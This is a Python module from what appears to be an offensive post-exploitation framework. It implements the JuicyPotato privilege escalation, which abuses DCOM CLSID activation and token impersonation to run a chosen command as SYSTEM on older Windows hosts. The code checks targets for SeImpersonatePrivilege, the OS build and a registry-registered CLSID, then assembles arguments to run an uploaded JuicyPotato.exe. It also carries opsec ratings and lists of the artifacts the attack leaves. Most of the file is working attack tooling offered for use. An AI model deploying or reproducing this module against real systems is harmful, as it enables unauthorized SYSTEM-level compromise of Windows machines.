"""
winxploit.modules.escalation.potato.juicy_potato - JuicyPotato
================================================================

Implements the JuicyPotato privilege escalation technique which abuses
DCOM CLSID activation to trigger NTLM authentication for token
impersonation.

**Mechanism**: JuicyPotato extends RottenPotato by allowing the operator
to select specific DCOM CLSIDs that trigger the SYSTEM-level NTLM
authentication.  This provides broader compatibility across different
Windows versions and service configurations.

The technique was extremely reliable until Microsoft hardened DCOM
activation on Windows 10 1809+ and Server 2019, which resolved the local
OXID redirect.

Affected OS: Windows 10 <= 1809, Windows Server 2016/2019 (early builds).

MITRE ATT&CK: T1134.001 (Access Token Manipulation: Token Impersonation)

:copyright: (c) 2026 Hackchive Labs
:license: Proprietary
"""

from __future__ import annotations

from typing import Any

from winxploit.core.module_base import (
    OpsecRating,
    OptionType,
    Reliability,
)
from winxploit.core.module_result import CheckResult
from winxploit.modules.escalation.potato.base import (
    PotatoModuleBase,
)


class JuicyPotato(PotatoModuleBase):
    """JuicyPotato privilege escalation via DCOM CLSID activation abuse.

    This variant allows selecting specific DCOM CLSIDs to trigger NTLM
    authentication.  It was the most reliable Potato technique until
    DCOM hardening on Windows 10 1809+ blocked local OXID resolution.

    A valid CLSID is required; the module provides a default (BITS) but
    operators may need to try alternatives depending on the target.
    """

    # -- Module metadata ---------------------------------------------------

    name = "escalation/potato/juicy_potato"
    description = (
        "JuicyPotato -- DCOM CLSID activation abuse for SYSTEM "
        "escalation (Windows 10 <= 1809, Server 2016/2019)"
    )
    authors = ["@ohpe", "@decoder_it", "Hackchive Labs"]
    references = [
        "https://ohpe.it/juicy-potato/",
        "https://github.com/ohpe/juicy-potato",
        "https://attack.mitre.org/techniques/T1134/001/",
    ]
    mitre_attack = ["T1134.001"]
    required_privileges = ["SeImpersonatePrivilege"]
    opsec_rating = OpsecRating.MEDIUM
    opsec_artifacts = [
        "Binary upload to target filesystem",
        "Process creation (JuicyPotato executable)",
        "DCOM activation (COM object instantiation)",
        "Local TCP listener on configurable port",
    ]
    reliability = Reliability.STABLE
    affected_os = [
        "Windows 10 (1607-1809)",
        "Windows Server 2016",
        "Windows Server 2019 (early builds)",
    ]

    variant_name = "juicy_potato"
    variant_binary = "JuicyPotato.exe"

    # -- Options -----------------------------------------------------------

    def _register_options(self) -> None:
        super()._register_options()
        self.register_option(
            name="PROCESS_NAME",
            description="Process name to spawn (for CreateProcessWithToken)",
            option_type=OptionType.STRING,
            required=False,
            default="cmd.exe",
        )
        self.register_option(
            name="CREATE_PROCESS",
            description="Process creation method: t=CreateProcessWithToken, u=CreateProcessAsUser, *=both",
            option_type=OptionType.ENUM,
            required=False,
            default="t",
            choices=["t", "u", "*"],
        )

    # -- Check -------------------------------------------------------------

    async def check(self, session: Any) -> CheckResult:
        """Check for SeImpersonatePrivilege, verify OS build < 1809, and
        validate the configured CLSID.

        JuicyPotato requires a valid DCOM CLSID that triggers SYSTEM-level
        NTLM authentication.  An invalid or inaccessible CLSID will cause
        the exploit to fail silently.
        """
        base_check = await super().check(session)
        if not base_check.vulnerable:
            return base_check

        details_parts: list[str] = []
        confidence = 0.85

        # OS build check
        try:
            stdout, _, _ = await self._exec(
                session, "wmic os get BuildNumber /value"
            )
            if stdout:
                for line in stdout.splitlines():
                    if "BuildNumber=" in line:
                        build = int(line.split("=")[1].strip())
                        if build >= 17763:  # >= 1809 (DCOM hardening)
                            return CheckResult.likely_vulnerable(
                                confidence=0.20,
                                details=(
                                    f"OS build {build} is >= 1809; "
                                    f"JuicyPotato is likely blocked by "
                                    f"DCOM hardening.  Consider GodPotato "
                                    f"or RoguePotato."
                                ),
                            )
                        details_parts.append(
                            f"OS build {build} is < 1809 (compatible)"
                        )
        except Exception:
            details_parts.append("OS build check inconclusive")
            confidence -= 0.10

        # CLSID pre-validation: verify the configured CLSID is accessible
        clsid = self.get_option("CLSID")
        if clsid:
            try:
                clsid_valid = await self._validate_clsid(session, clsid)
                if clsid_valid:
                    details_parts.append(
                        f"CLSID {clsid} is accessible on target"
                    )
                else:
                    details_parts.append(
                        f"CLSID {clsid} may not be valid on target -- "
                        f"consider trying alternative CLSIDs"
                    )
                    confidence -= 0.15
            except Exception:
                details_parts.append("CLSID validation inconclusive")
        else:
            details_parts.append(
                "No CLSID configured -- a valid CLSID is required"
            )
            confidence -= 0.20

        return CheckResult.likely_vulnerable(
            confidence=confidence,
            details="; ".join(details_parts),
        )

    async def _validate_clsid(self, session: Any, clsid: str) -> bool:
        """Check if a DCOM CLSID is registered and accessible on the target.

        Queries the registry to verify the CLSID exists under
        ``HKCR\\CLSID``.

        Args:
            session: Active session.
            clsid: CLSID string (e.g. ``"{4991d34b-...}"``).

        Returns:
            ``True`` if the CLSID appears to be registered.
        """
        cmd = f'reg query "HKCR\\CLSID\\{clsid}" /ve 2>nul'
        stdout, _, rc = await self._exec(session, cmd)
        return rc == 0 and clsid.lower() in stdout.lower() or "(default)" in stdout.lower()

    # -- Command args ------------------------------------------------------

    def _build_command_args(self) -> str:
        """Build JuicyPotato command-line arguments."""
        command = self.get_option("COMMAND")
        clsid = self.get_option("CLSID")
        port = self.get_option("LISTENER_PORT")
        create_process = self.get_option("CREATE_PROCESS")
        process_name = self.get_option("PROCESS_NAME")

        args = [
            f"-t {create_process}",
            f'-p "{process_name}"',
            f'-a "/c {command}"',
            f"-l {port}",
        ]

        if clsid:
            args.append(f"-c {clsid}")

        return " ".join(args)
